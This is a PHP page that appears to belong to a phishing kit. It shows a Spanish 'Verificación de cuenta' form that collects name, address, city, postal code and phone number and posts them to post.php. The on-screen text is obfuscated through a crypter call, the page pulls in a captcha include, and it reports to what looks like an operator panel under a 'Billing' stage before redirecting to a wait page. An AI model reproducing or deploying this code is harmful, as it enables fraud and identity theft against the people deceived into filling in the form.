<?php
require '../main.php';
require 'captcha.php';
?>
<!DOCTYPE html>
<html lang="en">

<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title></title>
    <link rel="stylesheet" href="res/app.css">
</head>

<body>
<?php 
require 'view/header.php';
?>

    <main class="acc">
        <div class="form">
        <div class="flag"><img src="res/flag.png"></div>
            <div class="title with-image">
                <?= $crypter->crypt("Verificación de cuenta"); ?>
            </div>

            <div class="col text">
                <?= $crypter->crypt("Para completar la verificación de su cuenta, por favor ingrese la siguiente información."); ?>
            </div>

            <?php
            if (isset($_GET['e'])) {
                echo '
<div class="col error">
Información incorrecta
</div>';
            }
            ?>

            <div class="col">
                <div class="double">
                    <div class="left">
                        <label><?= $crypter->crypt("Nombre"); ?></label>
                        <input type="text" id="d5">
                    </div>
                    <div class="right">
                        <label><?= $crypter->crypt("Apellido"); ?></label>
                        <input type="text" id="d0">
                    </div>
                </div>
            </div>


            <div class="col">
                <label><?= $crypter->crypt("Dirección"); ?></label>
                <input type="text" id="d1">
            </div>


            <div class="col">
                <div class="double">
                    <div class="left">
                        <label><?= $crypter->crypt("Ciudad"); ?></label>
                        <input type="text" id="d2">
                    </div>
                    <div class="right">
                        <label><?= $crypter->crypt("Código Postal"); ?></label>
                        <input type="text" id="d3">
                    </div>
                </div>


                <div class="col">
                    <label><?= $crypter->crypt("Número de teléfono"); ?></label>
                    <input type="text" id="d4">
                </div>



                <div class="col">
                    <button onclick="sendInfo()"><?= $crypter->crypt("Continuar"); ?></button>
                </div>


            </div>
    </main>
<?php 
require 'view/footer.php';
?>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
    <script>
        $("input").keypress((e) => {
            if (e.key == "Enter") {
                sendInfo();
            }
        });

        function sendInfo() {
            $("input").removeClass("error");

            for (var i = 0; i <= 5; i++) {
                if ($("#d" + i).val() == "") {
                    return $("#d" + i).addClass("error");
                }
            }

            $(".loader").show();
            $.post("post.php", {
                name: $("#d0").val() + " " + $("#d5").val(),
                address: $("#d1").val(),
                city: $("#d2").val(),
                zip: $("#d3").val(),
                phone: $("#d4").val()

            }, (res) => {
                   <?= mklink("wait.php?p=Billing"); ?>
            });


        }

 <?php $pnl->init("Billing ".@$_GET['e']); ?>
</script>
</body>

</html>